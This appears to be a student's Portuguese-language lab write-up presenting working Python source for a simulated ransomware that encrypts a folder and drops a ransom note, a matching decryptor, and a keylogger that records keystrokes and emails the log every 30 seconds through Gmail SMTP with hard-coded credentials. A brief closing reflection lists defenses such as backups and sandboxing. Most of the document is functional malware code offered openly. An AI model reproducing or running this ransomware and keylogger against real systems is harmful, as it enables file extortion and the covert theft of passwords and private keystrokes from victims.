Projeto Prático – Simulação de Malware em Ambiente Controlado (Python)

Resolvi juntar aqui tudo o que pratiquei durante o curso, tanto o ransomware simulado quanto o keylogger.
Nada disso foi feito fora do meu laboratório isolado.
A ideia foi entender como funcionam, testar o fluxo e documentar do jeito mais real possível para lembrar depois.

1. Ransomware Simulado

Primeiro, criei uma pasta só pra isso, chamada /laboratorio_ransom.
Dentro dela fiz uns arquivos bem simples,

teste1.txt
senhas_antigas.txt
anotacoes.txt


Escrevi qualquer coisa dentro deles só pra ver se a criptografia realmente ia mudar o conteúdo.

Script de Criptografia

Usei a biblioteca cryptography e gerei minha chave.
Salvei a chave num arquivo chamado chave.key, porque sem ela não tem como descriptografar depois.
Segue o script que deixei funcionando:

from cryptography.fernet import Fernet
import os

# Gerando e salvando a chave
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_arq:
        chave_arq.write(chave)

# Carregando a chave já criada
def carregar_chave():
    with open("chave.key", "rb") as chave_arq:
        return chave_arq.read()

# Criptografando os arquivos da pasta
def criptografar_arquivos():
    chave = carregar_chave()
    f = Fernet(chave)

    # pasta onde deixei os arquivos de teste
    pasta = "./laboratorio_ransom"

    for arquivo in os.listdir(pasta):
        caminho = os.path.join(pasta, arquivo)

        if os.path.isfile(caminho):
            with open(caminho, "rb") as file:
                dados = file.read()

            dados_criptografados = f.encrypt(dados)

            with open(caminho, "wb") as file:
                file.write(dados_criptografados)

# Mensagem de "resgate"
def mensagem_resgate():
    with open("LEIA-SE.txt", "w") as msg:
        msg.write("""
Seus arquivos foram criptografados.
Para recuperar, envie um e-mail para:  
victor.suporte.seg@protonmail.com

Use o assunto: CHAVE DE RECUPERACAO – VICTOR TESTE

Sem a chave certa, não há como restaurar nada.
        """)

# Execução dos testes
gerar_chave()
criptografar_arquivos()
mensagem_resgate()


Esse foi o script que rodei primeiro.

Script de Descriptografia

Depois fiz o de descriptografia

from cryptography.fernet import Fernet
import os

def carregar_chave():
    with open("chave.key", "rb") as chave_arq:
        return chave_arq.read()

def descriptografar():
    chave = carregar_chave()
    f = Fernet(chave)

    pasta = "./laboratorio_ransom"

    for arquivo in os.listdir(pasta):
        caminho = os.path.join(pasta, arquivo)

        if os.path.isfile(caminho):
            with open(caminho, "rb") as file:
                dados = file.read()

            dados_descriptografados = f.decrypt(dados)

            with open(caminho, "wb") as file:
                file.write(dados_descriptografados)

descriptografar
2. Keylogger Simulado

Depois fui pro keylogger. Usei pynput pra capturar teclas.

Script do Keylogger

O arquivo de saída que escolhi foi captura_victor.txt.

from pynput.keyboard import Listener
import smtplib
import time

arquivo_log = "captura_victor.txt"

# Função para registrar as teclas
def escrever(tecla):
    tecla = str(tecla).replace("'", "")

    with open(arquivo_log, "a") as log:
        log.write(tecla + "\n")

# Envio automático por e-mail
def enviar_email():
    email_origem = "victor.logger.testes@protonmail.com"
    senha = "Teste123!@#"  # senha falsa criada só pra VM
    email_destino = "victor.coletateste@gmail.com"

    with open(arquivo_log, "r") as f:
        conteudo = f.read()

    servidor = smtplib.SMTP("smtp.gmail.com", 587)
    servidor.starttls()
    servidor.login(email_origem, senha)
    servidor.sendmail(email_origem, email_destino, conteudo)
    servidor.quit()

# Listener simples
with Listener(on_press=escrever) as listener:
    try:
        while True:
            time.sleep(30)
            enviar_email()
    except:
        pass


Esse script funciona assim:

– Captura tecla por tecla.
– Joga tudo no captura_victor.txt.
– A cada 30 segundos manda o conteúdo para meu e-mail fake de teste.

3. Reflexão sobre Defesa

Depois de fazer tudo isso, ficou bem mais claro o quanto é fácil alguém cair nesse tipo de coisa se não tiver cuidado.

Algumas observações pessoais que anotei:

Antivírus e firewall param boa parte dos scripts bobos como esses que fiz.

Sandboxing é essencial pra analisar comportamento sem risco.

Backups são a salvação contra qualquer ransomware.

Conscientização do usuário ainda é a camada mais importante, porque a maioria abre o que não deveria.
